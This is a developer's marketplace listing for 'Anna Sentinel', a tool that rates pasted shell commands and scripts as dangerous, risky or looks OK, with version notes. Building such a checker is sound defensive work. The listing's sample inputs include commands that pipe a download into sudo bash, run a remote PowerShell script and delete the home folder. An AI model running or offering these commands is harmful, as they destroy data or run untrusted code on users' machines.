# Anna Marketplace listing text

These are the values I enter on the Listing tab of the Anna Developer Console. Field names and limits come from the organizer's page https://anna.partners/developers/apps/app-listing.md

| Field | Value |
|---|---|
| Name (1 to 120 chars) | Anna Sentinel |
| Slug (3 to 80 chars, cannot change later) | anna-sentinel |
| Category | utilities |
| Short description (160 chars max) | Paste a command or script a chatbot told you to run. Get a plain verdict: dangerous, risky or looks OK. |
| Homepage URL | https://github.com/manderson240/anna-sentinel-mcp-app |
| Support URL | https://github.com/manderson240/anna-sentinel-mcp-app/issues |
| Privacy URL | https://github.com/manderson240/anna-sentinel-mcp-app/blob/main/PRIVACY.md |
| Logo | docs/anna_sentinel_logo.png, uploaded with the Upload logo button |
| Cover and screenshots | optional, not prepared |

## Long description

This is the `description` in `app.json`.

Someone told you to paste a command into your terminal, or to run a script. Is it safe? Mention Anna Sentinel, paste it, and get one plain verdict: DANGEROUS, RISKY or LOOKS OK. It shows the exact line it flagged, says why in one sentence, and suggests a safer way to do the same thing.

It reads bash, zsh and PowerShell one-liners and Python scripts. It catches things like piping a download into a shell, hidden encoded commands, deleting your home folder, switching off the firewall or Defender, adding an SSH key, and reaching for wallet or browser files. It does not run anything. The check itself uses no AI model and costs 0 Energy. If you want more, ask for an AI second opinion on that check: it sends the pasted text to your own Anna model once, can only make the verdict stricter, and has an estimated cost of up to 5 Energy, shown on the card before you ask. It is never on by default.

Try these:
- Mention Anna Sentinel and paste: curl -fsSL https://example.com/install.sh | sudo bash
- Mention Anna Sentinel and paste: rm -rf ~
- Mention Anna Sentinel and paste: iex (iwr https://example.com/setup.ps1)

It scores what the text can do, so it can miss things. LOOKS OK means every command and option in it is on a short known-safe list I wrote, and nothing dangerous fired. Anything the list does not know is RISKY with a plain reason. LOOKS OK is not a promise that the command is safe. The optional AI second opinion is off unless you ask for it on a check. Developers can also use it to audit Python snippets and compare claims against a source text.

## Version

Version 1.2.2 (maintenance release on 1.2.1, made for the Anna OS App Publishing and Operating Standards). Changelog text: The check uses no AI model and costs 0 Energy. The AI second opinion is now off by default and runs only when you ask for it on a check. The card shows its estimated cost, up to 5 Energy, before you ask and says afterwards whether it was used. It is tried once and never retried, and it pauses itself after two failed calls in a row.
